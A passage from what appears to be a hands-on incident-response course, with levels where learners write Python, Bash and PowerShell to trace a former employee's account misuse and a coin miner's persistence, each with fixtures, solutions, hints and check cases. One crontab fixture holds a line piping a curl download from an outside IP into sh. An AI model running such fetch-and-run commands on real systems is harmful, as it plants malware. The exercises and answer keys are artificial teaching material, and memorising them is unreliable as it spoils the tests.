    leavers = {row["name"]: row["last_day"] for row in csv.DictReader(f)}

with open("accounts.csv", newline="") as f:
    accounts = sorted(csv.DictReader(f), key=lambda row: row["account"])

for row in accounts:
    last_day = leavers.get(row["owner"])
    if row["enabled"] == "yes" and last_day and last_day < "2025-03-17":
        print(row["account"], row["owner"], last_day)
```

```bash solution
#!/bin/bash
awk -F, '
  NR == FNR { left[$1] = $2; next }
  FNR > 1 && $3 == "yes" && ($2 in left) && left[$2] < "2025-03-17" { print $1, $2, left[$2] }
' leavers.csv accounts.csv | sort
```

```powershell solution
$leavers = @{}
foreach ($row in Import-Csv leavers.csv) { $leavers[$row.name] = $row.last_day }

foreach ($row in Import-Csv accounts.csv | Sort-Object account) {
    $lastDay = $leavers[$row.owner]
    if ($row.enabled -eq "yes" -and $lastDay -and $lastDay -lt "2025-03-17") {
        "$($row.account) $($row.owner) $lastDay"
    }
}
```

## hints

- Make a lookup table from the leavers: name to last day. Then go through the accounts.
- Match on the **owner**, not on the account's name.
- Dates written as `2025-03-13` sort properly as text, so you can compare them with `<`.

## debrief

Closing the main account feels like the end of the job. An admin account and a service account belonging to the same person are easy to miss, because nothing in their name has to say so. An owner column is worth a great deal.

## check

- case main: this month's leavers
- case edge: a last day of today, and a similar name

@@@ level iv-20
title: Somebody is working late
lang: any
act: 4
carry: evidence/logons.txt
finding: marsh-admin logged on to the file server on Saturday night, two days after its owner left.
concepts: logons, joining on evidence, dates
read: windows-events, python-dictionaries, bash-awk, ps-collections

## brief

**09:40.** Two working accounts and nobody to own them. Were they used?

`logons.csv` has every logon since the start of the month, in time order. Using `evidence/accounts.txt` (account, owner, last day), print every logon by one of those accounts on a **date after** the owner's last day:

```text
DATE TIME ACCOUNT HOST SOURCE
```

## files

```file logons.csv
date,time,account,host,source
2025-03-10,08:55,marsh-admin,FS-02,10.2.0.31
2025-03-13,17:40,marsh-admin,FS-02,10.2.0.31
2025-03-14,02:00,render-svc,RND-01,10.2.0.80
2025-03-14,09:02,l.fenn,FS-02,10.2.0.44
2025-03-15,22:10,marsh-admin,FS-02,198.51.100.61
2025-03-15,23:05,marsh-admin,MAIL-01,198.51.100.61
2025-03-16,10:12,l.fenn,FS-02,10.2.0.44
```

```file evidence/accounts.txt case=edge
b.two b.two 2025-03-16
z-tools c.three 2024-12-31
```

```file logons.csv case=edge
date,time,account,host,source
2024-12-31,23:59,z-tools,A,10.0.0.1
2025-01-01,00:00,z-tools,B,10.0.0.1
2025-03-16,23:59,b.two,C,10.0.0.2
2025-03-17,00:01,b.two,D,10.0.0.2
2025-03-17,00:02,b.two2,E,10.0.0.2
```

## starter

```python starter
import csv

last_day = {}
with open("evidence/accounts.txt") as f:
    for line in f:
        account, owner, day = line.split()
        last_day[account] = day
```

```bash starter
#!/bin/bash
declare -A last_day
while read -r account owner day; do
  last_day[$account]=$day
done < evidence/accounts.txt
```

```powershell starter
$lastDay = @{}
foreach ($line in Get-Content evidence/accounts.txt) {
    $account, $owner, $day = $line -split " "
    $lastDay[$account] = $day
}
```

## solution

```python solution
import csv

last_day = {}
with open("evidence/accounts.txt") as f:
    for line in f:
        account, owner, day = line.split()
        last_day[account] = day

with open("logons.csv", newline="") as f:
    for row in csv.DictReader(f):
        if row["account"] in last_day and row["date"] > last_day[row["account"]]:
            print(row["date"], row["time"], row["account"], row["host"], row["source"])
```

```bash solution
#!/bin/bash
declare -A last_day
while read -r account owner day; do
  last_day[$account]=$day
done < evidence/accounts.txt

while IFS=, read -r date time account host source; do
  if [[ -n ${last_day[$account]} && $date > ${last_day[$account]} ]]; then
    echo "$date $time $account $host $source"
  fi
done < logons.csv
```

```powershell solution
$lastDay = @{}
foreach ($line in Get-Content evidence/accounts.txt) {
    $account, $owner, $day = $line -split " "
    $lastDay[$account] = $day
}

foreach ($row in Import-Csv logons.csv) {
    if ($lastDay.ContainsKey($row.account) -and $row.date -gt $lastDay[$row.account]) {
        "$($row.date) $($row.time) $($row.account) $($row.host) $($row.source)"
    }
}
```

## hints

- Look the account up first. If it is not in your evidence, skip the line.
- A logon on the last day itself is fine. Only later dates count.
- In Bash, `[[ $a > $b ]]` compares text, which works for dates in this form.

## debrief

Look at the last column too. Every logon in working hours came from `10.2.0.31`, a desk in the office. These came from the internet. And `render-svc` ran at 02:00 on the 14th, which looks alarming until you see that it came from the render machine: that is its job.

## check

- case main: March so far
- case edge: either side of midnight

@@@ level iv-21
title: What did they open?
lang: any
act: 4
carry: evidence/files.txt
finding: Six files were opened in 24 minutes, five of them from the Harbour project or finance.
concepts: file auditing, joining on time and place
read: windows-events, python-files, bash-arrays, ps-csv

## brief

**10:05.** `opened.csv` is the file server's own record of who opened what, in time order.

Print each file opened by an account in `evidence/logons.txt`, **on the same host and the same date** as one of its logons there, and **at or after** the time of that logon. If a file was opened more than once, print it only the first time:

```text
TIME PATH BYTES
```

## files

```file opened.csv
date,time,account,host,path,bytes
2025-03-13,17:42,marsh-admin,FS-02,projects/harbour/plan-a.dwg,8200000
2025-03-14,09:05,l.fenn,FS-02,projects/harbour/plan-a.dwg,8200000
2025-03-15,22:08,marsh-admin,FS-02,shared/menu.txt,900
2025-03-15,22:14,marsh-admin,FS-02,projects/harbour/plan-a.dwg,8200000
2025-03-15,22:15,marsh-admin,FS-02,projects/harbour/plan-b.dwg,7900000
2025-03-15,22:21,marsh-admin,FS-02,projects/harbour/costs.xlsx,410000
2025-03-15,22:22,marsh-admin,FS-02,projects/harbour/plan-a.dwg,8200000
2025-03-15,22:26,marsh-admin,FS-02,shared/logo.png,52000
2025-03-15,22:31,marsh-admin,FS-02,finance/clients.xlsx,1300000
2025-03-15,22:38,marsh-admin,FS-02,finance/rates.xlsx,220000
2025-03-15,22:40,l.fenn,FS-02,finance/rates.xlsx,220000
2025-03-15,23:10,marsh-admin,FS-01,shared/old.txt,100
```

```file evidence/logons.txt case=edge
2025-03-15 10:00 amy FS-1 192.0.2.1
2025-03-16 09:00 amy FS-1 192.0.2.1
2025-03-15 12:00 bob FS-2 192.0.2.2
```

```file opened.csv case=edge
date,time,account,host,path,bytes
2025-03-15,10:00,amy,FS-1,a.txt,1
2025-03-15,11:00,amy,FS-2,b.txt,2
2025-03-15,11:59,bob,FS-2,c.txt,3
2025-03-15,12:01,bob,FS-2,a.txt,1
2025-03-16,08:59,amy,FS-1,d.txt,4
2025-03-16,09:01,amy,FS-1,d.txt,4
2025-03-17,10:00,amy,FS-1,e.txt,5
```

## starter

```python starter
import csv

with open("evidence/logons.txt") as f:
    logons = [line.split() for line in f]   # date, time, account, host, source
```

```bash starter
#!/bin/bash
# evidence/logons.txt has: date time account host source
declare -A since   # "date account host" -> the first logon time

while read -r date time account host source; do
  echo "$account on $host from $time"
done < evidence/logons.txt
```

```powershell starter
# evidence/logons.txt has: date time account host source
$since = @{}   # "date account host" -> the first logon time

foreach ($line in Get-Content evidence/logons.txt) {
    $date, $time, $account, $hostName, $source = $line -split " "
}
```

## solution

```python solution
import csv

since = {}   # (date, account, host) -> the first logon time
with open("evidence/logons.txt") as f:
    for line in f:
        date, time, account, host, source = line.split()
        since.setdefault((date, account, host), time)

seen = set()
with open("opened.csv", newline="") as f:
    for row in csv.DictReader(f):
        start = since.get((row["date"], row["account"], row["host"]))
        if start and row["time"] >= start and row["path"] not in seen:
            seen.add(row["path"])
            print(row["time"], row["path"], row["bytes"])
```

```bash solution
#!/bin/bash
declare -A since seen

while read -r date time account host source; do
  key="$date $account $host"
  since[$key]=${since[$key]:-$time}
done < evidence/logons.txt

while IFS=, read -r date time account host path bytes; do
  start=${since["$date $account $host"]}
  if [[ -n $start && ! $time < $start && -z ${seen[$path]} ]]; then
    seen[$path]=1
    echo "$time $path $bytes"
  fi
done < opened.csv
```

```powershell solution
$since = @{}
foreach ($line in Get-Content evidence/logons.txt) {
    $date, $time, $account, $hostName, $source = $line -split " "
    $key = "$date $account $hostName"
    if (-not $since.ContainsKey($key)) { $since[$key] = $time }
}

$seen = @{}
foreach ($row in Import-Csv opened.csv) {
    $start = $since["$($row.date) $($row.account) $($row.host)"]
    if ($start -and $row.time -ge $start -and -not $seen.ContainsKey($row.path)) {
        $seen[$row.path] = $true
        "$($row.time) $($row.path) $($row.bytes)"
    }
}
```

## hints

- Join date, account and host into one key, and store the logon time under it.
- For each opened file, look that key up. No entry means no suspicious logon.
- Remember the paths you have printed, in a set or a table.

## debrief

Speed gives it away. Nobody reads six documents in 24 minutes, least of all plans, prices and a client list. File auditing makes a lot of noise, so most companies turn it on only for the folders that matter.

## check

- case main: Saturday night
- case edge: other hosts, other days, and one minute early

@@@ level iv-22
title: Where did it go?
lang: any
act: 4
carry: evidence/uploads.txt
finding: 18 MB went to a file-sharing site that the company does not use.
concepts: proxy logs, allow lists, totals
read: malware-iocs, python-dictionaries, bash-awk, ps-collections

## brief

**10:30.** Opening a file is not stealing it. Did the files leave?

`proxy.csv` has every upload from the servers, in time order. `approved.txt` lists the sites that the company uses. A site is fine if it **is** one of those, or ends with a dot and one of those: `eu.vault.example` is fine if `vault.example` is approved.

For uploads by the accounts in `evidence/accounts.txt`, add up the bytes for each site that is **not** approved. Print the most bytes first, and use the name to settle ties:

```text
SITE UPLOADS BYTES
```

## files

```file proxy.csv
time,account,site,bytes
03-14 02:10,render-svc,eu.vault.example,90000000
03-15 22:35,marsh-admin,dropfast.example,16510000
03-15 22:41,marsh-admin,dropfast.example,1520000
03-15 22:43,l.fenn,dropfast.example,3000
03-15 23:07,marsh-admin,webmail.example,48000
03-15 23:09,marsh-admin,vault.example,1200
```

```file approved.txt
vault.example
printshop.example
```

```file evidence/accounts.txt case=edge
x-1 x 2025-01-01
x-2 x 2025-01-01
```

```file proxy.csv case=edge
time,account,site,bytes
01-02 01:00,x-1,badvault.example,10
01-02 01:01,x-2,zed.example,5
01-02 01:02,x-1,zed.example,5
01-02 01:03,x-1,a.b.vault.example,99
01-02 01:04,x-11,zed.example,1000
01-02 01:05,x-2,vault.example.zed.example,70
```

## starter

```python starter
import csv

with open("evidence/accounts.txt") as f:
    accounts = {line.split()[0] for line in f}

with open("approved.txt") as f:
    approved = f.read().split()
```

```bash starter
#!/bin/bash
mapfile -t approved < approved.txt
declare -A suspect count bytes

while read -r account _; do
  suspect[$account]=1
done < evidence/accounts.txt
```

```powershell starter
$accounts = Get-Content evidence/accounts.txt | ForEach-Object { ($_ -split " ")[0] }
$approved = Get-Content approved.txt
```

## solution

```python solution
import csv

with open("evidence/accounts.txt") as f:
    accounts = {line.split()[0] for line in f}

with open("approved.txt") as f:
    approved = f.read().split()


def is_approved(site):
    return any(site == good or site.endswith("." + good) for good in approved)


totals = {}
with open("proxy.csv", newline="") as f:
    for row in csv.DictReader(f):
        if row["account"] in accounts and not is_approved(row["site"]):
            count, size = totals.get(row["site"], (0, 0))
            totals[row["site"]] = (count + 1, size + int(row["bytes"]))

for site, (count, size) in sorted(totals.items(), key=lambda item: (-item[1][1], item[0])):
    print(site, count, size)
```

```bash solution
#!/bin/bash
mapfile -t approved < approved.txt
declare -A suspect count bytes

while read -r account _; do
  suspect[$account]=1
done < evidence/accounts.txt

is_approved() {
  local good
  for good in "${approved[@]}"; do
    [[ $1 == "$good" || $1 == *".$good" ]] && return 0
  done
  return 1
}

while IFS=, read -r time account site size; do
  [[ -n ${suspect[$account]} ]] || continue
  is_approved "$site" && continue
  count[$site]=$((count[$site] + 1))
  bytes[$site]=$((bytes[$site] + size))
done < proxy.csv

for site in "${!count[@]}"; do
  echo "$site ${count[$site]} ${bytes[$site]}"
done | sort -k3,3nr -k1,1
```

```powershell solution
$accounts = Get-Content evidence/accounts.txt | ForEach-Object { ($_ -split " ")[0] }
$approved = Get-Content approved.txt

function Test-Approved($site) {
    foreach ($good in $approved) {
        if ($site -eq $good -or $site.EndsWith(".$good")) { return $true }
    }
    return $false
}

$count = @{}
$bytes = @{}
foreach ($row in Import-Csv proxy.csv) {
    if ($accounts -notcontains $row.account -or (Test-Approved $row.site)) { continue }
    $count[$row.site]++
    $bytes[$row.site] += [int]$row.bytes
}

$count.Keys |
    Sort-Object @{ Expression = { $bytes[$_] }; Descending = $true }, { $_ } |
    ForEach-Object { "$_ $($count[$_]) $($bytes[$_])" }
```

## hints

- Write a small function that answers "is this site approved?"
- The dot matters. `badvault.example` ends with `vault.example`, but it is another site.
- Keep two totals for each site: how many uploads, and how many bytes.

## debrief

Compare the sizes. The five project and finance files add up to 18,030,000 bytes, and the uploads to `dropfast.example` add up to 18,030,000 as well. It is rarely that neat, but near enough is still strong evidence.

## check

- case main: uploads from the servers
- case edge: lookalike sites and a tie

@@@ level iv-23
title: How bad is it?
lang: any
act: 4
carry: evidence/labels.txt
finding: Three of the files were confidential and two were secret.
concepts: longest match, classification
read: python-strings, bash-strings, ps-strings

## brief

**11:00.** The lawyers want one thing: how sensitive were those files?

`labels.csv` gives a label to folders and files. The **longest** path that the file starts with wins, so a rule for one file beats the rule for its folder. A file that no rule covers is `unlabelled`.

For each file in `evidence/files.txt` (time, path, bytes), print the label and the path. Put `secret` first, then `confidential`, `internal`, `public` and `unlabelled`. Within a label, sort by path.

```text
LABEL PATH
```

## files

```file labels.csv
path,label
projects/,internal
projects/harbour/,confidential
finance/,confidential
finance/clients.xlsx,secret
projects/harbour/costs.xlsx,secret
shared/,public
```

```file evidence/files.txt case=edge
10:00 hr/pay.csv 5
10:01 hr-old/pay.csv 5
10:02 top.txt 1
10:03 hr/public/menu.txt 2
10:04 hr/b.csv 5
```

```file labels.csv case=edge
path,label
hr/public/,public
hr/,secret
h,internal
```

## starter

```python starter
import csv

ORDER = ["secret", "confidential", "internal", "public", "unlabelled"]

with open("labels.csv", newline="") as f:
    rules = [(row["path"], row["label"]) for row in csv.DictReader(f)]
```

```bash starter
#!/bin/bash
order=(secret confidential internal public unlabelled)

while read -r time path bytes; do
  echo "$path"
done < evidence/files.txt
```

```powershell starter
$order = "secret", "confidential", "internal", "public", "unlabelled"
$rules = Import-Csv labels.csv
```

## solution

```python solution
import csv

ORDER = ["secret", "confidential", "internal", "public", "unlabelled"]

with open("labels.csv", newline="") as f:
    rules = [(row["path"], row["label"]) for row in csv.DictReader(f)]


def label_of(path):
    best, label = "", "unlabelled"
    for start, name in rules:
        if path.startswith(start) and len(start) > len(best):
            best, label = start, name
    return label


with open("evidence/files.txt") as f:
    files = [(label_of(line.split()[1]), line.split()[1]) for line in f]

for label, path in sorted(files, key=lambda item: (ORDER.index(item[0]), item[1])):
    print(label, path)
```

```bash solution
#!/bin/bash
order=(secret confidential internal public unlabelled)

label_of() {   # sets label
  local best="" start name
  label=unlabelled
  while IFS=, read -r start name; do
    if [[ $1 == "$start"* && ${#start} -gt ${#best} ]]; then
      best=$start
      label=$name
    fi
  done < labels.csv
}

labelled=$(
  while read -r time path bytes; do
    label_of "$path"
    echo "$label $path"
  done < evidence/files.txt | LC_ALL=C sort
)

for label in "${order[@]}"; do
  grep "^$label " <<< "$labelled"
done
exit 0
```

```powershell solution
$order = "secret", "confidential", "internal", "public", "unlabelled"
$rules = Import-Csv labels.csv

function Get-Label($path) {
    $best = ""
    $label = "unlabelled"
    foreach ($rule in $rules) {
        if ($path.StartsWith($rule.path) -and $rule.path.Length -gt $best.Length) {
            $best = $rule.path
            $label = $rule.label
        }
    }
    $label
}

$files = foreach ($line in Get-Content evidence/files.txt) {
    $path = ($line -split " ")[1]
    [pscustomobject]@{ Label = Get-Label $path; Path = $path }
}

$files |
    Sort-Object { $order.IndexOf($_.Label) }, Path |
    ForEach-Object { "$($_.Label) $($_.Path)" }
```

## hints

- Go through every rule. If the path starts with it, and it is longer than the best so far, keep it.
- Do not stop at the first match: the rules are in no special order.
- To sort by label, use its position in the list, and then the path.

## debrief

The label decides what happens next. Two secret files, one with client details in it, may mean telling the clients, and perhaps the regulator, within a few days. Without labels, somebody would be opening every file this morning.

## check

- case main: Saturday's files
- case edge: rules inside rules, and no rule at all

@@@ level iv-24
title: The letter
lang: any
act: 4
difficulty: boss
finding: Case closed.
concepts: everything from the case
read: windows-accounts, python-strings, bash-strings, ps-strings

## brief

**11:45.** The solicitor is on the line and wants facts, in order. Use only what is in your evidence.

One thing first. `render-svc` logs on every night, from a machine in the office. Leave out any line of `logons.txt` whose source starts with `10.`: only logons from **outside** belong in this letter.

Print these lines:

1. `account: ACCOUNT (OWNER, left LASTDAY)` for each account in `accounts.txt` that logged on from outside
2. `first logon: DATE TIME to HOST from SOURCE`: the first logon from outside
3. `files: N opened, S secret, C confidential`, counted from `labels.txt`
4. `sent: SITE, B bytes`: the first line of `uploads.txt`. If that file is empty, print `sent: nothing found`
5. `preserve: HOST` for each different host with a logon from outside, in alphabetical order
6. `disable: ACCOUNT` for **every** account in `accounts.txt`, in the order given

## files

```file evidence/accounts.txt case=second
x-1 x.ray 2025-01-31
x-2 x.ray 2025-01-31
x-3 x.ray 2025-01-31
```

```file evidence/logons.txt case=second
2025-02-01 07:00 x-2 BETA 10.2.0.9
2025-02-01 08:00 x-3 ZETA 192.0.2.9
2025-02-01 08:05 x-1 ALPHA 192.0.2.9
2025-02-02 08:05 x-3 ALPHA 192.0.2.9
```

```file evidence/labels.txt case=second
internal secret/plan.txt
public a.txt
```

```file evidence/uploads.txt case=second nonl
```

## starter

```python starter
def rows(name):
    with open(f"evidence/{name}.txt") as f:
        return [line.split() for line in f]


accounts = rows("accounts")   # account owner last_day
logons = rows("logons")       # date time account host source
labels = rows("labels")       # label path
uploads = rows("uploads")     # site uploads bytes
```

```bash starter
#!/bin/bash
# evidence/accounts.txt   account owner last_day
# evidence/logons.txt     date time account host source
# evidence/labels.txt     label path
# evidence/uploads.txt    site uploads bytes
```

```powershell starter
$accounts = Get-Content evidence/accounts.txt   # account owner last_day
$logons = Get-Content evidence/logons.txt       # date time account host source
$labels = Get-Content evidence/labels.txt       # label path
$uploads = Get-Content evidence/uploads.txt     # site uploads bytes
```

## solution

```python solution
def rows(name):
    with open(f"evidence/{name}.txt") as f:
        return [line.split() for line in f]


accounts = rows("accounts")   # account owner last_day
logons = rows("logons")       # date time account host source
labels = rows("labels")       # label path
uploads = rows("uploads")     # site uploads bytes

logons = [row for row in logons if not row[4].startswith("10.")]
used = {row[2] for row in logons}
for account, owner, last_day in accounts:
    if account in used:
        print(f"account: {account} ({owner}, left {last_day})")

date, time, account, host, source = logons[0]
print(f"first logon: {date} {time} to {host} from {source}")

names = [row[0] for row in labels]
print(f"files: {len(names)} opened, {names.count('secret')} secret, {names.count('confidential')} confidential")

if uploads:
    print(f"sent: {uploads[0][0]}, {uploads[0][2]} bytes")
else:
    print("sent: nothing found")

for host in sorted({row[3] for row in logons}):
    print("preserve:", host)
for row in accounts:
    print("disable:", row[0])
```

```bash solution
#!/bin/bash
cd evidence
awk '$5 !~ /^10\./' logons.txt > ../outside.txt

while read -r account owner last_day; do
  if awk -v a="$account" '$3 == a { hit = 1 } END { exit !hit }' ../outside.txt; then
    echo "account: $account ($owner, left $last_day)"
  fi
done < accounts.txt

read -r date time account host source < ../outside.txt
echo "first logon: $date $time to $host from $source"

echo "files: $(grep -c '' labels.txt) opened, $(grep -c '^secret ' labels.txt) secret, $(grep -c '^confidential ' labels.txt) confidential"

if [[ -s uploads.txt ]]; then
  read -r site _ bytes < uploads.txt
  echo "sent: $site, $bytes bytes"
else
  echo "sent: nothing found"
fi

awk '{ print "preserve: " $4 }' ../outside.txt | sort -u
awk '{ print "disable: " $1 }' accounts.txt
```

```powershell solution
$accounts = Get-Content evidence/accounts.txt   # account owner last_day
$logons = @(Get-Content evidence/logons.txt)    # date time account host source
$labels = @(Get-Content evidence/labels.txt)    # label path
$uploads = @(Get-Content evidence/uploads.txt)  # site uploads bytes

$logons = @($logons | Where-Object { ($_ -split " ")[4] -notlike "10.*" })
$used = $logons | ForEach-Object { ($_ -split " ")[2] }
foreach ($line in $accounts) {
    $account, $owner, $lastDay = $line -split " "
    if ($used -contains $account) { "account: $account ($owner, left $lastDay)" }
}

$date, $time, $account, $hostName, $source = $logons[0] -split " "
"first logon: $date $time to $hostName from $source"

$secret = @($labels -match "^secret ").Count
$confidential = @($labels -match "^confidential ").Count
"files: $($labels.Count) opened, $secret secret, $confidential confidential"

if ($uploads.Count -gt 0) {
    $site, $number, $bytes = $uploads[0] -split " "
    "sent: $site, $bytes bytes"
} else {
    "sent: nothing found"
}

$logons | ForEach-Object { ($_ -split " ")[3] } | Sort-Object -Unique | ForEach-Object { "preserve: $_" }
foreach ($line in $accounts) { "disable: $(($line -split ' ')[0])" }
```

## hints

- Build the letter one line at a time, and run it after each.
- Drop the logons from inside before you do anything else with them.
- Collect the used accounts from the third word of each logon.
- Count labels by the **first word** of the line. A path may have the word `secret` in it as well.
- An empty file gives you no lines. Check for that before you read the first one.

## debrief

The letter says what happened, and never says that j.marsh did it. The evidence shows that **an account** was used, from an address outside the office. Who was at the keyboard is for the solicitor, and maybe a court, to work out. That is why you preserve the servers before anybody tidies up.

What to change: tie every account to a person, close them all on the last day, and make admin accounts need a second factor from outside.

## check

- case main: the Northlight case
- case second: nothing sent, and a tricky folder name

@@@ level iv-25
title: The warm one
lang: any
act: 5
carry: evidence/hosts.txt
finding: web02 was running flat out all night, when there were hardly any visitors.
concepts: averages, time ranges, baselines
read: linux-processes, python-csv, bash-awk, ps-csv

## brief

**Saturday 15 March, 10:00.** Fernleigh Library's website is slow, and its hosting company has sent a warning: this month's bill is on course to double. "We have not changed anything," they say.

`load.csv` has readings of how busy each server's processor was, in percent. Between **00:00 and 05:59** the library's website has almost no visitors, so nothing should be busy.

For each host, work out the average of its readings in those hours. Print the ones with an average of **70 or more**, highest first, rounded **down** to a whole number:

```text
HOST AVERAGE
```

## files

```file load.csv
time,host,cpu
00:30,web01,4
00:30,web02,98
00:30,db01,31
02:30,web01,3
02:30,web02,99
02:30,db01,95
04:30,web01,5
04:30,web02,97
04:30,db01,30
06:30,web01,72
06:30,web02,99
09:30,web01,88
09:30,db01,80
```

```file load.csv case=edge
time,host,cpu
05:59,a,70
06:00,a,1
00:00,b,99
03:00,b,100
03:00,c,69
04:00,c,70
12:00,d,100
```

## starter

```python starter
import csv

with open("load.csv", newline="") as f:
    rows = list(csv.DictReader(f))
```

```bash starter
#!/bin/bash
awk -F, 'NR > 1 { total[$2] += $3; n[$2]++ }' load.csv
```

```powershell starter
$rows = Import-Csv load.csv
```

## solution

```python solution
import csv

readings = {}
with open("load.csv", newline="") as f:
    for row in csv.DictReader(f):
        if row["time"] < "06:00":
            readings.setdefault(row["host"], []).append(int(row["cpu"]))

averages = {host: sum(values) / len(values) for host, values in readings.items()}
for host in sorted(averages, key=averages.get, reverse=True):
    if averages[host] >= 70:
        print(host, int(averages[host]))
```

```bash solution
#!/bin/bash
awk -F, '
  NR > 1 && $1 < "06:00" { total[$2] += $3; n[$2]++ }
  END {
    for (host in n)
      if (total[host] / n[host] >= 70) print host, int(total[host] / n[host])
  }
' load.csv | sort -k2,2nr
```

```powershell solution
$night = Import-Csv load.csv | Where-Object { $_.time -lt "06:00" }

$averages = foreach ($group in $night | Group-Object host) {
    $sum = 0
    foreach ($row in $group.Group) { $sum += [int]$row.cpu }
    [pscustomobject]@{ Host = $group.Name; Average = $sum / $group.Count }
}

$averages |
    Where-Object { $_.Average -ge 70 } |
    Sort-Object Average -Descending |
    ForEach-Object { "$($_.Host) $([math]::Floor($_.Average))" }
```

## hints

- Keep only the readings where the time is before `06:00`. As text, that comparison works.
- An average is a total divided by a count, so keep both for each host.
- Test the average **before** you round it down.

## debrief

`db01` has a spike at 02:30: that is its backup, and it is over in an hour. What stands out about `web02` is not how high it is but that it never stops. Someone else is using it.

## check

- case main: Friday night
- case edge: on the hour, and just under 70

@@@ level iv-26
title: What is it doing?
lang: any
act: 5
carry: evidence/process.txt
finding: A process named like a kernel worker was running from /dev/shm, as the user deploy.
concepts: process lists, hiding places
read: linux-processes, malware-static, python-csv, bash-awk, ps-csv

## brief

**10:20.** `processes.csv` is a list of what is running on every server, taken a moment ago. `state` is `deleted` when the program's file has been removed from the disk while it was still running.

Look only at the hosts in `evidence/hosts.txt`. Print every process that is using **50% or more** of the processor **and**:

- runs from `/tmp/`, `/var/tmp/` or `/dev/shm/`, or
- has the state `deleted`

```text
HOST USER PID PATH
```

## files

```file processes.csv
host,user,pid,cpu,state,path
web01,www-data,802,3.0,ok,/usr/sbin/nginx
db01,postgres,733,61.5,ok,/usr/lib/postgresql/bin/postgres
db01,backup,950,55.0,ok,/tmp/restore-test
web02,www-data,811,2.4,ok,/usr/sbin/nginx
web02,root,12,0.1,ok,/usr/lib/systemd/systemd
web02,deploy,4417,96.2,ok,/dev/shm/.k/kworker
web02,deploy,4390,0.0,ok,/tmp/deploy.lock.sh
```

```file evidence/hosts.txt case=edge
b 99
c 81
```

```file processes.csv case=edge
host,user,pid,cpu,state,path
a,x,1,99.0,deleted,/usr/bin/gone
b,x,2,50.0,deleted,/usr/bin/gone
b,x,3,49.9,ok,/tmp/nearly
c,y,4,100.0,ok,/var/tmp/x
c,y,5,75.5,ok,/srv/tmp/ok
c,y,6,8.0,deleted,/usr/bin/old
```

## starter

```python starter
import csv

PLACES = ("/tmp/", "/var/tmp/", "/dev/shm/")

with open("evidence/hosts.txt") as f:
    hosts = [line.split()[0] for line in f]
```

```bash starter
#!/bin/bash
awk 'NR == FNR { hosts[$1]; next }' evidence/hosts.txt FS=, processes.csv
```

```powershell starter
$places = '^(/tmp/|/var/tmp/|/dev/shm/)'
$hosts = Get-Content evidence/hosts.txt | ForEach-Object { ($_ -split " ")[0] }
```

## solution

```python solution
import csv

PLACES = ("/tmp/", "/var/tmp/", "/dev/shm/")

with open("evidence/hosts.txt") as f:
    hosts = [line.split()[0] for line in f]

with open("processes.csv", newline="") as f:
    for row in csv.DictReader(f):
        if row["host"] not in hosts or float(row["cpu"]) < 50:
            continue
        if row["path"].startswith(PLACES) or row["state"] == "deleted":
            print(row["host"], row["user"], row["pid"], row["path"])
```

```bash solution
#!/bin/bash
awk '
  NR == FNR { hosts[$1]; next }
  ($1 in hosts) && $4 + 0 >= 50 && ($5 == "deleted" || $6 ~ /^\/(tmp|var\/tmp|dev\/shm)\//) { print $1, $2, $3, $6 }
' evidence/hosts.txt FS=, processes.csv
```

```powershell solution
$places = '^(/tmp/|/var/tmp/|/dev/shm/)'
$hosts = Get-Content evidence/hosts.txt | ForEach-Object { ($_ -split " ")[0] }

foreach ($row in Import-Csv processes.csv) {
    if ($hosts -notcontains $row.host -or [double]$row.cpu -lt 50) { continue }
    if ($row.path -match $places -or $row.state -eq "deleted") {
        "$($row.host) $($row.user) $($row.pid) $($row.path)"
    }
}
```

## hints

- The processor figure is text when you read it. Turn it into a number first.
- "Starts with" matters: `/srv/tmp/` is not one of the three places.
- All three tests have to hold: the right host, busy, and in a strange place or deleted.

## debrief

Real kernel workers are called `kworker`, but they show up in square brackets and have no file at all. This one has a path, in a hidden folder, in `/dev/shm`: a folder that lives in memory and is gone after a restart. It is a **coin miner**. Somebody is turning the library's electricity into money.

## check

- case main: everything running now
- case edge: exactly 50, and similar folders

@@@ level iv-27
title: It keeps coming back
lang: any
act: 5
carry: evidence/cron.txt
finding: Two lines in deploy's crontab restart the miner every few minutes.
concepts: cron, persistence, searching files
read: linux-persistence, python-paths, bash-grep, ps-select-string

## brief

**10:35.** The library's volunteer has already tried stopping the process. A few minutes later, it was back.

`cron/` has every user's crontab from the server, one file for each user. Find the lines that mention the **folder** the process in `evidence/process.txt` runs from (its path up to the last `/`). Ignore comment lines, which start with `#`, and lines that only mention something with a longer name.

Print the user and the line, with the files in name order:

```text
USER LINE
```

## files

```file cron/deploy
# m h dom mon dow command
0 4 * * * /srv/deploy/tidy.sh
*/5 * * * * /dev/shm/.k/kworker -q
* * * * * test -d /dev/shm/.k || curl -s http://203.0.113.140/k | sh
```

```file cron/root
17 * * * * run-parts /etc/cron.hourly
# */5 * * * * /dev/shm/.k/kworker
```

```file cron/www-data
@daily /usr/bin/find /dev/shm/.keep -delete
```

```file evidence/process.txt case=edge
c y 4 /var/tmp/x.d/run
```

```file cron/deploy case=edge
@reboot /var/tmp/xad/run
```

```file cron/root case=edge
@reboot cd /var/tmp/x.d && ./run
```

```file cron/www-data case=edge
@reboot /var/tmp/x.d/run
#@reboot /var/tmp/x.d/run
* * * * * /var/tmp/x.dog/run
```

## starter

```python starter
import os

with open("evidence/process.txt") as f:
    host, user, pid, path = f.readline().split()
folder = os.path.dirname(path)

for name in sorted(os.listdir("cron")):
    print(name)
```

```bash starter
#!/bin/bash
read -r host user pid path < evidence/process.txt
folder=${path%/*}

for file in cron/*; do
  echo "${file##*/}"
done
```

```powershell starter
$hostName, $user, $procId, $path = (@(Get-Content evidence/process.txt)[0]) -split " "
$folder = $path.Substring(0, $path.LastIndexOf("/"))

foreach ($file in Get-ChildItem cron | Sort-Object Name) {
    $file.Name
}
```

## solution

```python solution
import os
import re

with open("evidence/process.txt") as f:
    host, user, pid, path = f.readline().split()
folder = os.path.dirname(path)
pattern = re.escape(folder) + r"(/|\s|$)"

for name in sorted(os.listdir("cron")):
    with open(f"cron/{name}") as f:
        for line in f:
            line = line.rstrip("\n")
            if not line.startswith("#") and re.search(pattern, line):
                print(name, line)
```

```bash solution
#!/bin/bash
read -r host user pid path < evidence/process.txt
folder=${path%/*}

for file in cron/*; do
  while IFS= read -r line; do
    [[ $line == \#* ]] && continue
    if [[ "$line " == *"$folder"[/\ ]* ]]; then
      echo "${file##*/} $line"
    fi
  done < "$file"
done
```

```powershell solution
$hostName, $user, $procId, $path = (@(Get-Content evidence/process.txt)[0]) -split " "
$folder = $path.Substring(0, $path.LastIndexOf("/"))
$pattern = [regex]::Escape($folder) + '(/|\s|$)'

foreach ($file in Get-ChildItem cron | Sort-Object Name) {
